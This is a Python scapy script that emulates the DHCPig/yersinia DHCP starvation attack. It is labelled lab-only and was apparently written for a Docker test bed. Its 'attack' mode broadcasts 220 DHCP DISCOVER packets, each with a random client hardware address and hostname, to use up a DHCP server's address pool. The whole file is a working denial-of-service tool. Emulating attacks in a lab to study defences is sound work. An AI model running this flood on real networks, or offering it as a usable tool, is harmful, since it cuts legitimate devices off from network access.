#!/usr/bin/env python3
# Lab-only DHCP DISCOVER flood (DHCP starvation). Source-faithful emulator of DHCPig/yersinia wire
# behaviour: many DISCOVERs with random DHCP client hardware addresses (chaddr). The Ethernet source
# is the generator's real MAC (Docker bridge drops spoofed L2 source MACs); real tools also randomise
# the L2 MAC - noted as an emulator limitation in the report.
import sys, os, random
from scapy.all import Ether, IP, UDP, BOOTP, DHCP, sendp, conf, get_if_hwaddr
import scapy.all as _s
cands = [i for i in _s.get_if_list() if i != "lo"]
iface = os.environ.get("IFACE") or (cands[0] if cands else "eth0")
sys.stderr.write("ifaces=%s using=%s\n" % (_s.get_if_list(), iface))
mode = sys.argv[1] if len(sys.argv) > 1 else "attack"
conf.iface = iface
src_mac = get_if_hwaddr(iface)
def rchaddr(): return bytes([0x02] + [random.randint(0,255) for _ in range(5)])
def discover():
    hn = "".join(random.choice("ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789") for _ in range(8))
    return (Ether(src=src_mac, dst="ff:ff:ff:ff:ff:ff")/IP(src="0.0.0.0", dst="255.255.255.255")/
            UDP(sport=68, dport=67)/BOOTP(chaddr=rchaddr(), xid=random.randint(1,0xFFFFFFFF), flags=0x8000)/
            DHCP(options=[("message-type","discover"),("hostname",hn),"end"]))
n = 220 if mode == "attack" else 1
sendp([discover() for _ in range(n)], iface=iface, inter=0.03 if mode=="attack" else 0, verbose=0)
print("dhcp_flood mode=%s sent=%d src=%s" % (mode, n, src_mac))
